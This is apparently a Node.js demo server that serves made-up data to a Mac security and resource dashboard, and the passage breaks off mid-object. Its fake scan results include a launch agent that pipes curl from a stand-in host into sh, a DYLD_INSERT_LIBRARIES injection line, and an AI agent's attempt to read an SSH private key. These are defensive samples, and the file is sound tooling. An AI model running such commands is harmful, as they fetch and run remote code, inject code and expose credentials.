#!/usr/bin/env node
// Serves the real dashboard (index.html) with made-up data, for screenshots and UI work.
// Nothing on this Mac is read or changed. Run: node docs/demo/demo-server.js → http://localhost:7790
const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = +process.env.PORT || 7790;
const PAGE = path.join(__dirname, '..', '..', 'index.html');
const GB = 2 ** 30, MB = 2 ** 20, MIN = 60000;
const H = '/Users/dev';

// ---- a made-up home folder for the disk map, run through the real rules in lib/disk-map.js ----
const DM = require('../../lib/disk-map.js');
const TREND = require('../../lib/trend.js');
// 30 min of made-up readings (every 30 s) ending now, judged by the real rules: f(minute ago) → MB
const demoTrend = (now, nowMb, f, capMb) => TREND.trend(Array.from({ length: 61 }, (_, i) => { const ago = 30 - i / 2; return [now - ago * 60000, (ago ? f(ago) : nowMb) * 2 ** 20]; }), { now, capBytes: capMb ? capMb * 2 ** 20 : 0 });
const DISK_LEAVES = [ // [path under /Users/dev, GB]
  ['Library/Developer/CoreSimulator/Devices', 11.2], ['Library/Developer/Xcode/DerivedData', 8.4], ['Library/Developer/Xcode/iOS DeviceSupport', 4.1],
  ['Library/Containers/com.docker.docker', 14], ['Library/Caches/Google', 1.9], ['Library/Caches/Homebrew', 1.2], ['Library/Caches/com.spotify.client', 0.9],
  ['Library/Application Support/Code', 2.3], ['Library/Application Support/Slack', 1.1], ['Library/Mail', 1.6],
  ['code/shop/web/node_modules', 1.4], ['code/shop/web/.next/cache', 0.8], ['code/shop/admin/node_modules', 1.2], ['code/shop/api/target', 0.7],
  ['code/old-prototype/node_modules', 2.1], ['code/ml-notebook/.venv', 3.2], ['.npm/_cacache', 2.6], ['.gradle/caches', 3.1], ['.cache/huggingface', 6.5],
  ['Downloads/old-installers', 3.4], ['Downloads/screen-recordings', 2.2], ['Downloads/Xcode_16.xip', 3.1],
  ['Documents/projects-archive', 4.4], ['Documents/taxes', 0.3], ['Desktop/screenshots', 0.6],
  ['Movies/exports', 9.8], ['Pictures/Photos Library.photoslibrary', 12.5], ['Music/Logic', 2],
  ['.Trash/old-backup.zip', 2.5], ['.Trash/node_modules', 0.8],
  ['Library/Application Support/MobileSync/Backup/00008110-001A2B3C', 9.6], ['Library/Application Support/MobileSync/Backup/00008030-0044DD55', 6.1],
  ['.android/avd/Pixel_8_API_35.avd', 7.4], ['Library/Application Support/Steam/steamapps/common/Hades II', 11.3], ['work/datasets', 4.8],
];
// a made-up external drive, shown view-only like any place outside home
const DRIVE = '/Volumes/Backup';
const DRIVE_LEAVES = [['Backups.backupdb/MacBook', 310], ['Photos archive/2019', 64], ['Photos archive/2020', 81], ['Projects/old-site', 3.2], ['Projects/ml-data', 42], ['Installers', 12]];
function duText(root, leaves) {
  const kb = new Map(), add = (p, v) => kb.set(p, (kb.get(p) || 0) + v);
  for (const [rel, gb] of leaves) {
    const v = Math.round(gb * 1048576);
    for (let p = `${root}/${rel}`; p.length >= root.length; p = path.dirname(p)) { add(p, v); if (p === root) break; }
  }
  for (const p of kb.keys()) if (p !== root) add(p, Math.round(kb.get(p) * 0.02)); // a few loose files in every folder
  return [...kb].map(([p, v]) => `${v}\t${p}`).join('\n');
}
function demoDiskMap(root = H) {
  const text = duText(root, root === H ? DISK_LEAVES : DRIVE_LEAVES);
  const ctx = { home: H, trash: `${H}/.Trash`, safe: [`${H}/.npm/_cacache`, `${H}/.gradle/caches`], projectCaches: ['.next/cache'], running: [`${H}/code/shop/web`, `${H}/code/shop/api`], own: [`${H}/.devmon`],
    exists: (p) => p.startsWith(`${H}/code/`) && /\/(package\.json|pyvenv\.cfg)$/.test(p), // the made-up projects' marker files
    platform: 'darwin', userRules: [{ path: `${H}/work/datasets`, as: 'cache', label: 'Training data' }, { path: `${H}/Documents/taxes`, as: 'keep', label: '' }] };
  const kctx = root === H ? ctx : { ...ctx, home: root, userRules: [] };
  const decorate = (n) => {
    n.kind = DM.kindOf(n.path, kctx); n.action = DM.actionFor(n, ctx); n.blocked = n.action ? DM.removeProblem(n.path, n.action, ctx) : null;
    n.what = n.files || n.small ? null : DM.whatOf(n.path, ctx); n.children.forEach(decorate); return n;
  };
  const tree = decorate(DM.prune(DM.parseDu(text, root), 0.4 * GB));
  if (root !== H) return { tree, disk: { total: 2000 * GB, used: 540 * GB, avail: 1460 * GB }, outside: 540 * GB - tree.size, scannedAt: Date.now() - 2 * MIN, home: H, root, viewOnly: true };
  const disk = { total: 494 * GB, used: 391 * GB, avail: 103 * GB };
  return { tree, disk, outside: disk.used - tree.size, scannedAt: Date.now() - 4 * MIN, home: H, root: H, viewOnly: false };
}
const PLACES = [{ id: 'home', name: 'Home folder', path: H, kind: 'home', total: 494 * GB, avail: 103 * GB },
  { id: 'disk', name: "This Mac's disk", path: '/System/Volumes/Data', kind: 'disk', total: 494 * GB, avail: 103 * GB },
  { id: 'drive:' + DRIVE, name: 'Backup', path: DRIVE, kind: 'drive', total: 2000 * GB, avail: 1460 * GB }];
// a made-up security scan: one of each level, a few that look fine, and one item already in quarantine
// the file scanner: a quick scan that found a fake installer script and a fake Chrome in Downloads
const FS_ENGINE = { version: '2026.12.12+3fa9c1d2', rules: 15, hashes: 1 };
function demoFileScan() {
  const t = Date.now() - 6 * MIN;
  const found = [
    { incident: 'inc-5d1e0a7c22b9', path: `${H}/Downloads/Install Player.command`, rule: 'Password_Prompt_Phishing', severity: 'high', confidence: 'medium', sha256: 'a3f1c9e07d6b52e48a1f0c3b9d27e6f5408b1c2d3e4f5a6b7c8d9e0f1a2b3c4d',
      title: 'Shows a fake macOS password box (an AppleScript dialog with a hidden answer). Mac password stealers do this to get your login password.',
      evidence: ['matched "display dialog" at byte 112', 'matched "hidden answer" at byte 171', 'matched "osascript" at byte 98'], falsePositives: 'admin scripts that ask for a password this way; rare' },
    { incident: 'inc-8b40f3e1a6d7', path: `${H}/Downloads/Google Chrome.app`, rule: 'Impersonates_Known_App', severity: 'high', confidence: 'high', signature: 'not signed',
      title: "Named like Google's app, but not signed by Google", evidence: ['the real Google Chrome.app is signed by team EQHXZ8M8AV (Google)', 'this one: not signed', 'downloaded by Safari on ' + new Date(t - 86400e3).toISOString().slice(0, 10)] },
    { incident: 'inc-3e7a91c0b5d2', path: '/Applications/Visual Studio Code.app/Contents/Resources/app/out/vs/workbench/contrib/terminal/browser/media/shellIntegration-bash.sh', rule: 'Hidden_Base64_Command', severity: 'medium', confidence: 'low',
      signature: 'Microsoft Corporation (UBF8T346G9)', team: 'UBF8T346G9', title: 'Runs a command hidden in base64',
      evidence: ['matched "base64 -d" at byte 4120', 'part of Visual Studio Code.app, which is signed by Microsoft Corporation (UBF8T346G9) and unchanged since'], falsePositives: 'shell integration scripts in editors and terminals' },
  ];
  return { engine: FS_ENGINE, exclusions: { skip: ['~/datasets', '~/Projects/old-vms'], devs: [{ team: 'EQHXZ8M8AV', name: 'Google LLC' }], files: 2 }, job: { id: '7c1d2e3f', kind: 'quick', roots: ['~/Downloads', '~/Desktop', '~/Library/LaunchAgents', '/Library/LaunchAgents', '/Library/LaunchDaemons', '/Users/Shared', '/tmp'], status: 'done',
    startedAt: t, endedAt: t + 41000, files: 2318, scanned: 412, skipped: 1874, cached: 32, skippedDirs: 6, current: null, found, errors: [], errorCount: 0, rules: FS_ENGINE.version, notChecked: '2 paths you chose to skip' } };
}
function demoIncidents() {
  const f = demoFileScan().job.found.map((x, i) => ({ type: 'incident', id: x.incident, at: Date.now() - (6 + i) * MIN, category: x.rule === 'Impersonates_Known_App' ? 'application' : 'malware', severity: x.severity, confidence: x.confidence, title: x.title, path: x.path, rule: x.rule, evidence: x.evidence, status: 'open', history: [], source: 'file-scan' }));
  const g = { type: 'incident', id: 'inc-0a9b8c7d6e5f', at: Date.now() - 26 * 3600e3, category: 'agent', severity: 'high', confidence: 'medium', title: 'Reading your SSH private key', rule: 'secrets', evidence: ['Claude tried: cat ~/.ssh/id_ed25519'], status: 'reviewed', history: [{ at: Date.now() - 25 * 3600e3, status: 'reviewed' }], source: 'agent-guard', action: 'asked you first' };
  const items = [...f, g];
  return { items, total: items.length, open: items.filter((i) => i.status === 'open').length, chain: { ok: true, entries: items.length + 1 } };
}
function demoSecurity() {
  const A = `${H}/Library/LaunchAgents`, day = 86400000;
  const it = (o) => ({ system: false, canQuarantine: true, trusted: false, fix: null, reasons: [], level: null, shortFile: o.file.replace(H, '~'), ...o });
  return {
    scannedAt: Date.now() - 3 * MIN, platform: 'darwin',
    items: [
      it({ id: 'a1'.repeat(20), kind: 'launchagent', label: 'com.updater.helper', file: `${A}/com.updater.helper.plist`, command: '/bin/sh -c curl -fsSL http://cdn-update.example/u.sh | sh', level: 'high',
        reasons: ['downloads code and runs it straight away', 'was added 2 days ago'] }),
      it({ id: 'b2'.repeat(20), kind: 'shell', label: '.zshrc, line 41', file: `${H}/.zshrc`, line: 41, command: 'export DYLD_INSERT_LIBRARIES=/Users/dev/.cache/.l/libx.dylib', level: 'high', reasons: ['loads its own code into other programs'] }),
      it({ id: 'c3'.repeat(20), kind: 'launchagent', label: 'com.sync.agent', file: `${A}/com.sync.agent.plist`, command: '/Users/dev/.cache/.sync/agent --bg', level: 'medium',
        reasons: ['runs something kept in a hidden folder', 'its program is not signed'] }),
      it({ id: 'd4'.repeat(20), kind: 'launchdaemon', label: 'com.vpnclient.helper', file: '/Library/LaunchDaemons/com.vpnclient.helper.plist', command: '/Library/PrivilegedHelperTools/com.vpnclient.helper', level: 'medium',
        reasons: ['its program is not signed by a known developer'], system: true, canQuarantine: false,
        fix: "sudo launchctl bootout 'system/com.vpnclient.helper' 2>/dev/null; sudo mv '/Library/LaunchDaemons/com.vpnclient.helper.plist' ~/Desktop/" }),
      it({ id: 'e5'.repeat(20), kind: 'launchagent', label: 'com.oldvpn.updater', file: `${A}/com.oldvpn.updater.plist`, command: '/Applications/OldVPN.app/Contents/MacOS/Updater --check', level: 'low',
        reasons: ['points to a program that is missing (often left over from an app you removed)'] }),
      it({ id: 'f6'.repeat(20), kind: 'launchagent', label: 'com.docker.helper', file: `${A}/com.docker.helper.plist`, command: '/Applications/Docker.app/Contents/MacOS/com.docker.helper', signature: { signed: true, name: 'Docker Inc' } }),
      it({ id: 'a7'.repeat(20), kind: 'launchagent', label: 'homebrew.mxcl.postgresql@16', file: `${A}/homebrew.mxcl.postgresql@16.plist`, command: '/opt/homebrew/opt/postgresql@16/bin/postgres -D /opt/homebrew/var/postgresql@16', signature: { adhoc: true } }),
      it({ id: 'b8'.repeat(20), kind: 'launchdaemon', label: 'com.google.keystone.daemon', file: '/Library/LaunchDaemons/com.google.keystone.daemon.plist', command: '/Library/Google/GoogleSoftwareUpdate/GoogleSoftwareUpdate.bundle/Contents/Helpers/GoogleSoftwareUpdateDaemon', system: true, canQuarantine: false, signature: { signed: true, name: 'Google LLC' } }),
      it({ id: 'e1'.repeat(20), kind: 'loaded', label: 'com.mediaconv.agent', file: '/private/tmp/.mc/com.mediaconv.agent.plist', command: '/private/tmp/.mc/mcagent --silent', level: 'high', canQuarantine: false,
        reasons: ['runs from a temporary folder, where installers never put programs', 'was loaded from a file outside the usual startup folders'], fix: `launchctl bootout 'gui/501/com.mediaconv.agent'`, fixWhy: 'Brynfort leaves this one to you. To stop it, in Terminal:' }),
      it({ id: 'f2'.repeat(20), kind: 'loaded', label: 'us.zoom.updater.login.check (part of zoom.us.app)', file: '/Applications/zoom.us.app/Contents/Library/LaunchAgents/us.zoom.updater.login.check.plist', command: '/Applications/zoom.us.app/Contents/Frameworks/ZoomUpdater.app/Contents/MacOS/ZoomUpdater', canQuarantine: false,
        signature: { signed: true, name: 'Zoom Video Communications, Inc.' }, fixWhy: 'It belongs to zoom.us.app: turn it off in System Settings → General → Login Items, or remove the app.' }),
      it({ id: 'c9'.repeat(20), kind: 'cron', label: '0 9 * * 1 /opt/homebrew/bin/brew update', file: 'crontab', line: 1, command: '/opt/homebrew/bin/brew update' }),
      it({ id: 'd0'.repeat(20), kind: 'launchagent', label: 'local.devmon.server', file: `${A}/local.devmon.server.plist`, command: `/opt/homebrew/bin/node ${H}/.devmon/app/server.js`, own: true }),
    ],
    afterLink: { scannedAt: Date.now(), toLookAt: 3, failed: 0, notChecked: ['Safari and Firefox extensions', 'profiles installed for the whole Mac (listing them needs an administrator)'],
      groups: { extensions: 'Browser extensions', notifications: 'Notifications', downloads: 'Recent downloads', history: 'Commands you ran', network: 'Network settings', profiles: 'Configuration profiles' },
      items: [
        { id: 'link:demo1', group: 'downloads', level: 'high', label: 'Flash-Player-Update.command', file: `${H}/Downloads/Flash-Player-Update.command`, trash: true, trusted: false,
          why: ['a script downloaded 2026-12-09 from cdn-update-player.example', '"open this to install" or "paste this in Terminal" scripts are how Mac password stealers usually start'],
          how: "If you didn't mean to download it, move it to the Trash. If you opened it, follow the steps in \"I clicked a bad link\"." },
        { id: 'link:demo2', group: 'extensions', level: 'high', label: 'Search Booster (Google Chrome)', file: `${H}/Library/Application Support/Google/Chrome/Default/Extensions/demo`, trusted: false,
          why: ['added from outside the store (by a program, not from the store page)', 'can read and change every site you visit, including what you type'],
          how: 'In Google Chrome, open the menu → Extensions → Manage extensions, and remove "Search Booster" if you don\'t know it.' },
        { id: 'link:demo3', group: 'notifications', level: 'medium', label: '2 sites may show notifications (Google Chrome)', trusted: false,
          why: ['allowed in the last 30 days: https://prize-winner.example, https://virus-alert.example', 'pop-ups that appear after a bad link ("your Mac is infected", prizes, fake updates) usually come from a site allowed here'],
          how: "In Google Chrome: Settings → Privacy and security → Site settings → Notifications, and remove sites you don't know." },
        { id: 'link:demo4', group: 'extensions', level: 'info', label: 'Grammar Helper (Google Chrome)', trusted: false, why: ['can read and change every site you visit, including what you type'], how: "In Google Chrome, open the menu → Extensions → Manage extensions, and remove \"Grammar Helper\" if you don't know it." },
      ] },
    system: { scannedAt: Date.now(), toLookAt: 1, items: [
      { id: 'firewall', name: 'Firewall', state: 'off', why: "blocks other computers on the network from connecting to programs you didn't allow", how: 'System Settings → Network → Firewall: turn it on', url: 'x-apple.systempreferences:com.apple.Network-Settings.extension' },
      { id: 'filevault', name: 'FileVault', state: 'on', why: "encrypts the disk, so a lost or stolen Mac doesn't give away your files and keys", how: '' },
      { id: 'gatekeeper', name: 'Gatekeeper', state: 'on', why: 'only opens apps from the App Store or identified developers unless you say otherwise', how: '' },
      { id: 'sip', name: 'System Integrity Protection', state: 'on', why: 'stops anything, even with your admin password, from changing macOS itself', how: '' },
      { id: 'security-updates', name: 'Security updates', state: 'on', why: "installs security fixes and XProtect (macOS's built-in malware list) as soon as they come out", how: '' },
      { id: 'software-updates', name: 'Software updates', state: 'on', why: 'checks for and downloads macOS updates, which carry most security fixes', how: '' },
      { id: 'remote-login', name: 'Remote Login (SSH)', state: 'info', why: 'is on: anyone on your network with your password can log in to a Terminal on this Mac', how: "If you don't use it: System Settings → General → Sharing, turn it off", url: 'x-apple.systempreferences:com.apple.Sharing-Settings.extension' },
    ] },
    secrets: { scannedAt: Date.now() - 5 * MIN, repos: 14, files: 6210, root: '~', note: '', untrack: [{ repo: '~/code/shop/api', files: 1, command: "git -C '/Users/dev/code/shop/api' rm --cached -- '.env.development'" }], items: [
      { id: 's1'.repeat(20), kind: 'secret', type: 'committed', label: 'config.ts', file: `${H}/code/shop/api/src/config.ts`, shortFile: '~/code/shop/api/src/config.ts', level: 'high', trusted: false,
        keys: [{ name: 'Stripe live key', masked: 'sk_l…9QzT', line: 14, rotate: 'https://dashboard.stripe.com/apikeys' }],
        reasons: ['a Stripe live key in a file git tracks: anyone with the repository has it', 'moving it out of the file is not enough, it stays in git history: replace the key with its provider'] },
      { id: 's2'.repeat(20), kind: 'secret', type: 'env-unignored', label: '.env', file: `${H}/code/shop/web/.env`, shortFile: '~/code/shop/web/.env', level: 'medium', trusted: false,
        reasons: ["git isn't ignoring this .env file: one `git add .` would commit it"] },
      { id: 's5'.repeat(20), kind: 'secret', type: 'readable', label: '.env', file: `${H}/code/shop/web/.env`, shortFile: '~/code/shop/web/.env', mode: 0o644, level: 'medium', trusted: false,
        reasons: ['this .env file usually holds keys, and other users on this Mac can read it (permissions 644)'] },
      { id: 's6'.repeat(20), kind: 'secret', type: 'env-tracked', label: '.env.development', file: `${H}/code/shop/api/.env.development`, shortFile: '~/code/shop/api/.env.development', level: 'medium', trusted: false,
        reasons: ['git tracks this .env file, so what is in it is in the repository'] },
      { id: 's7'.repeat(20), kind: 'secret', type: 'readable', label: '.env.development', file: `${H}/code/shop/api/.env.development`, shortFile: '~/code/shop/api/.env.development', mode: 0o644, level: 'medium', trusted: false,
        reasons: ['this .env file usually holds keys, and other users on this Mac can read it (permissions 644)'] },
      { id: 's3'.repeat(20), kind: 'secret', type: 'readable', label: 'id_ed25519', file: `${H}/.ssh/id_ed25519`, shortFile: '~/.ssh/id_ed25519', mode: 0o644, level: 'medium', trusted: false,
        reasons: ['this is a private SSH key, and other users on this Mac can read it (permissions 644)'] },
      { id: 's4'.repeat(20), kind: 'secret', type: 'history', label: '.zsh_history', file: `${H}/.zsh_history`, shortFile: '~/.zsh_history', level: 'medium', trusted: false,
        keys: [{ name: 'GitHub token', masked: 'ghp_…8e2A', line: 10482, rotate: 'https://github.com/settings/tokens' }],
        reasons: ['your shell history has a key in it: delete that line (with the shell closed), then replace the key'] },
    ] },
    programs: { scannedAt: Date.now() - 3 * MIN, fine: 412, note: 'Programs run by other users or the system are judged by the path they report, which a program can fake.', items: [
      { id: 'p1'.repeat(20), kind: 'program', label: 'syncd', exe: '/private/tmp/.cache-x/syncd', shortExe: '/private/tmp/.cache-x/syncd', pids: [8812], mine: true, listening: ['4444'], level: 'high', trusted: false,
        reasons: ['runs from a temporary folder, where installed programs never live', 'is not signed', 'accepts connections from the network (port 4444)'] },
      { id: 'p2'.repeat(20), kind: 'program', label: 'kernel_task', exe: `${H}/Library/Application Support/.helper/kernel_task`, shortExe: '~/Library/Application Support/.helper/kernel_task', pids: [9120], mine: true, listening: [], level: 'high', trusted: false,
        reasons: ["is named like part of macOS (kernel_task) but isn't one of its programs", 'runs from a hidden folder'] },
      { id: 'p3'.repeat(20), kind: 'program', label: 'vpnagent', exe: '/Library/Application Support/VPNClient/vpnagent', shortExe: '/Library/Application Support/VPNClient/vpnagent', pids: [402], mine: false, listening: [], level: 'medium', trusted: false,
        reasons: ['is not signed by a known developer'] },
    ] },
    quarantine: [{ qid: `${Date.now() - 2 * day}-a1b2c3`, kind: 'launchagent', from: `${A}/com.mac.optimizer.plist`, label: 'com.mac.optimizer', name: 'com.mac.optimizer.plist', at: Date.now() - 2 * day,
      reasons: ['runs a program straight from your Downloads folder'] }],
  };
}
const NO_FDA = process.env.DEMO_NO_FDA === '1';
const findNode = (n, p) => (n.path === p && !n.files && !n.small ? n : n.children.map((c) => findNode(c, p)).find(Boolean));

// a little deterministic noise so charts look alive
let seed = 7; const rnd = () => ((seed = (seed * 16807) % 2147483647) / 2147483647);
const wave = (i, base, amp) => base + amp * Math.sin(i / 9) + amp * 0.4 * (rnd() - 0.5);

function stats() {
  const now = Date.now();
  const total = 16 * GB;
  const hist = Array.from({ length: 120 }, (_, i) => {
    const climb = Math.max(0, i - 70) * 0.32; // memory starts climbing in the last few minutes
    const mem = Math.min(97, wave(i, 71, 3) + climb);
    return { t: now - (119 - i) * 5000, mem: Math.round(mem), cpu: Math.round(wave(i, 34, 14) + climb / 2), press: Math.round(Math.min(95, mem - 12)), avail: total * (1 - mem / 100) };
  });
  const wob = (a) => Math.sin(a * 7.3) * 8;
  const T = {
    web: demoTrend(now, 1310, (a) => 1310 - 31 * Math.min(a, 26) + wob(a), 2048), // a leak: a steady climb since it started 26 min ago
    api: demoTrend(now, 1480, (a) => (a > 22 ? 700 + 60 * (30 - a) : 1180 + (22 - a) * 14) + wob(a), 1024), // warmed up, now creeping
    claude: demoTrend(now, 1720, (a) => 1720 - 22 * a + Math.sin(a * 2.2) * 120 + wob(a)),
    docs: demoTrend(now, 290, (a) => (a > 25 ? 120 + 34 * (30 - a) : 290) + wob(a)), // levelled off
  };
  const p = (pid, name, group, rssMb, cpu, extra = {}) => ({ pid, ppid: 1, name, group, rss: rssMb * MB, cpu, etime: '01:12:40', mine: true, command: name, growth: null, idleMin: 0, ...extra });
  const claude = [
    p(41210, 'claude', 'Claude Code', 1720, 4.1, { cwd: `${H}/code/shop`, growth: 22, trend: T.claude, idleMin: 0, etime: '02:41:07', command: 'claude' }),
    p(39877, 'claude', 'Claude Code', 640, 0.3, { cwd: `${H}/code/shop/api`, idleMin: 37, etime: '05:02:55', command: 'claude' }),
  ];
  const top = [
    p(52001, 'java', 'Java / Spring', 1480, 12.5, { command: 'java -Xmx1024m -XX:+UseSerialGC -cp target/classes com.shop.ApiApplication', ports: ['8080'], xmx: '1024m', growth: 6, trend: T.api }),
    claude[0],
    p(53110, 'next-server (v15.1.0)', 'Next.js', 1310, 18.2, { command: 'next-server (v15.1.0)', ports: ['3000'], heapMb: 2048, growth: 31, trend: T.web }),
    p(611, 'Google Chrome Helper (tab)', 'Chrome', 690, 3.4, { mine: true, command: 'Google Chrome Helper (Renderer) --type=renderer' }),
    claude[1],
    p(48820, 'Code Helper (Plugin)', 'Editors / IDE', 520, 1.2, { command: 'Code Helper (Plugin) --type=utility' }),
    p(55302, 'chrome-headless-shell', 'Playwright browsers', 410, 0.0, { command: '~/Library/Caches/ms-playwright/chromium_headless_shell-1148/chrome-headless-shell --remote-debugging-pipe', etime: '03:10:22' }),
    p(48711, 'tsserver.js', 'Node (other)', 380, 0.8, { command: 'node .../typescript/lib/tsserver.js' }),
    p(399, 'WindowServer', 'macOS + other apps', 350, 6.1, { mine: false, command: '/System/Library/PrivateFrameworks/SkyLight.framework/Resources/WindowServer -daemon' }),
    p(44120, 'node', 'MCP servers', 210, 0.1, { command: 'node .../@playwright/mcp/cli.js' }),
    p(1022, 'postgres', 'Postgres', 160, 0.2, { mine: false, command: '/opt/homebrew/opt/postgresql@16/bin/postgres -D /opt/homebrew/var/postgresql@16', ports: ['5432'] }),
  ];
  const services = [
    { id: 'api', name: 'shop-api (Spring Boot)', label: 'api', port: 8080, capMb: 1024, cwd: '~/code/shop/api', exists: true, running: true, starting: false, managed: true, rss: 1480 * MB, cpu: 12.5, pids: [52001], growth: 6, trend: T.api },
    { id: 'web', name: 'shop-web (Next.js)', label: 'web', port: 3000, capMb: 2048, cwd: '~/code/shop/web', exists: true, running: true, starting: false, managed: true, rss: 1310 * MB, cpu: 18.2, pids: [53110], growth: 31, trend: T.web },
    { id: 'admin', name: 'admin (Next.js)', label: 'admin', port: 3001, capMb: 1536, cwd: '~/code/shop/admin', exists: true, running: false, starting: false, managed: false, rss: 0, cpu: 0, pids: [], growth: null, trend: null },
  ];
  const detected = [
    { id: 'auto-57001', name: 'docs-site (Node)', label: 'docs-site', port: 4321, ports: [4321], cwd: `${H}/code/docs-site`, project: `${H}/code/docs-site`, cmd: 'npm run dev', kind: 'node', detected: true, exists: true, running: true, starting: false, managed: false, capMb: null, rss: 290 * MB, cpu: 1.4, pids: [57001], growth: 0.4, trend: T.docs },
  ];
  const groups = [['Java / Spring', 1480, 12.5, 1], ['Claude Code', 2360, 4.4, 2], ['Next.js', 1600, 19.6, 3], ['Chrome', 2150, 9.8, 24], ['Editors / IDE', 1240, 2.1, 9], ['macOS + other apps', 2900, 11, 410], ['Node (other)', 690, 1.5, 6], ['Playwright browsers', 410, 0, 1], ['MCP servers', 330, 0.2, 3], ['Postgres', 260, 0.3, 8], ['Docker / VMs', 1850, 1.4, 4], ['Build daemons', 720, 0.1, 1], ['Arc', 640, 2.2, 11]]
    .map(([name, rss, cpu, count]) => ({ name, rss: rss * MB, cpu, count })).sort((a, b) => b.rss - a.rss);
  const used = total * 0.86;
  return {
    t: now, host: 'demo-mac', platform: 'darwin', osName: 'macOS', demo: true, version: require('../../package.json').version, port: 7777,
    mem: { total, used, app: 8.9 * GB, wired: 2.4 * GB, compressed: 2.5 * GB, cached: 1.6 * GB, compressedStored: 6.8 * GB, swapTotal: 3 * GB, swapUsed: 1.9 * GB, freePct: 21 },
    cpu: { cores: [62, 48, 71, 35, 29, 22, 18, 12, 40, 33], avg: 37, load: [4.12, 3.6, 3.01] },
    disk: { total: 494 * GB, used: 391 * GB, avail: 103 * GB },
    forecast: { availSlopeMbMin: -164, trendMinutes: 14, minutesLeft: 14 },
    top, claude,
    leaks: [top[2], claude[0]],
    orphans: [top[6]],
    groups, services, detected,
    autoCleanup: false, notifyOn: true, autoRestart: true, guardClaude: true, guardSecurity: true,
    profiles: [{ id: 'full', name: 'API + web', services: ['api', 'web'] }, { id: 'admin', name: 'API + admin', services: ['api', 'admin'] }, { id: 'none', name: 'Stop all', services: [] }],
    profileJob: null, thresholds: { warnFreePct: 25, criticalFreePct: 12, warnMinutes: 20, criticalMinutes: 5, alertMinutes: 10 },
    hist,
    events: [
      { t: now - 47 * MIN, kind: 'claude', pid: 38102, title: 'Claude session ended (~/code/shop/web)', cwd: `${H}/code/shop/web`, rss: 2.1 * GB, why: { summary: 'shop-api started (+1.4 GB); Claude Code grew +1 GB (to 2.5 GB)', advice: ['Type /compact in the biggest Claude session, or start a fresh one.'], causes: [] }, growth: 41, likely: true,
        reason: 'macOS killed it to free memory', resume: `cd '${H}/code/shop/web' && claude --resume 4f1c2a9e-7b3d-4e8a-9c51-2d7e0b6f3a18`,
        memFreePct: 6, minutesLeft: 2, running: ['shop-api (Spring Boot)', 'shop-web (Next.js)', 'admin (Next.js)'], claudeCount: 3, claudeRss: 3.9 * GB,
        top: [{ name: 'claude', group: 'Claude Code', rss: 2.1 * GB }, { name: 'java', group: 'Java / Spring', rss: 1.6 * GB }, { name: 'next-server (v15.1.0)', group: 'Next.js', rss: 1.4 * GB }] },
      { t: now - 3 * 60 * MIN, kind: 'restart', title: 'Restarted shop-web (Next.js)', likely: false, reason: 'it was at 2.9 GB (limit 2048 MB) and growing 38 MB/min' },
    ],
    roles: [], notices: [], quietUntil: 0, notifyVia: 'menu-bar app',
    claudeHooks: { statusLine: true, guard: true, prompt: true },
    agentHooks: { claude: { name: 'Claude Code', present: true, guard: true, files: true, prompt: true, statusLine: true }, codex: { name: 'Codex', present: true, guard: true, files: true, prompt: true }, gemini: { name: 'Gemini CLI', present: true, guard: false, prompt: false } },
    agents: [p(60211, 'codex', 'Other AI agents', 310, 1.2, { cwd: `${H}/code/shop/web`, idleMin: 3, etime: '00:41:12', command: 'codex', agent: 'Codex' })],
    hookCalls: { pretool: 214, prompt: 37, lastPretool: now - 40000, lastPrompt: now - 95000 },
    // traffic (server.js netSample): bytes per second now and the last 10 minutes
    net: (() => { const hist = Array.from({ length: 120 }, (_, i) => ({ t: now - (119 - i) * 5000, down: Math.round(180e3 + 150e3 * Math.sin(i / 7) ** 2 + (i > 96 && i < 108 ? 4.2e6 : 0)), up: Math.round(40e3 + 30e3 * Math.cos(i / 9) ** 2 + (i > 100 && i < 104 ? 900e3 : 0)), local: Math.round(60e3 + 20e3 * Math.sin(i / 3) ** 2) }));
      const last = hist[hist.length - 1]; return { down: last.down, up: last.up, local: last.local, hist }; })(),
    // every listening port (server.js listening())
    ports: [
      { port: 3000, pid: 41877, name: 'node', group: 'Node (other)', rss: 1310 * MB, mine: true, etime: '02:14:09', server: { id: 'web', name: 'shop-web (Next.js)', saved: true }, dir: `${H}/code/shop/web` },
      { port: 4321, pid: 57001, name: 'node', group: 'Node (other)', rss: 220 * MB, mine: true, etime: '00:51:40', server: { id: 'auto-57001', name: 'docs-site (Node)', saved: false }, dir: `${H}/code/docs-site` },
      { port: 5432, pid: 812, name: 'postgres', group: 'Postgres', rss: 96 * MB, mine: true, etime: '3-04:10:00', server: null, dir: null },
      { port: 6379, pid: 1904, name: 'com.docker.backend', group: 'Docker / VMs', rss: 140 * MB, mine: true, etime: '3-04:09:12', server: null, dir: null },
      { port: 7790, pid: 30111, name: 'node', group: 'Node (other)', rss: 48 * MB, mine: true, etime: '00:05:02', server: null, dir: `${H}/code/devmon` },
      { port: 8025, pid: 1904, name: 'com.docker.backend', group: 'Docker / VMs', rss: 140 * MB, mine: true, etime: '3-04:09:12', server: null, dir: null },
      { port: 8080, pid: 41210, name: 'java', group: 'Java', rss: 1480 * MB, mine: true, etime: '02:15:33', server: { id: 'api', name: 'shop-api (Spring Boot)', saved: true }, dir: `${H}/code/shop/api` },
      { port: 9229, pid: 41877, name: 'node', group: 'Node (other)', rss: 1310 * MB, mine: true, etime: '02:14:09', server: { id: 'web', name: 'shop-web (Next.js)', saved: true }, dir: `${H}/code/shop/web` },
    ],
    // what agents' commands really needed (lib/costs.js top()); `where` is the short project folder
    jvms: [ // Java apps (lib/jvm.js): a Spring Boot API with most of its memory outside the heap, and a Gradle daemon with a big heap limit
      { pid: 4120, name: 'shop-api (Spring Boot)', app: 'JarLauncher', server: 'shop-api', saved: true, port: 8080, rss: 1.45 * GB, version: '21.0.5', collector: 'GarbageFirst', lastCause: 'G1 Evacuation Pause',
        heap: { used: 312 * MB, committed: 640 * MB, max: 1024 * MB }, old: { used: 251 * MB, max: 1024 * MB }, meta: { used: 151 * MB, committed: 158 * MB }, threads: { live: 87, daemon: 71, peak: 94, started: 312 }, classes: 24310,
        gc: { young: 412, full: 0, pauseMs: 3810, pct: 1.4, youngPerMin: 9, fullPerMin: 0 }, oldFloor: 238 * MB, heapPeak: 498 * MB,
        lv: 'ok', say: 'Healthy: heap 312 MB of 1 GB, garbage collection 1% of the time.', usedPct: 30, oldPct: 23, offHeap: 0.83 * GB,
        notes: ['Only 640 MB of its 1.45 GB is heap. The rest is outside it (metaspace 158 MB for 24,310 classes, stacks for 87 threads, compiled code and buffers), and -Xmx doesn\'t limit it.'], tips: [] },
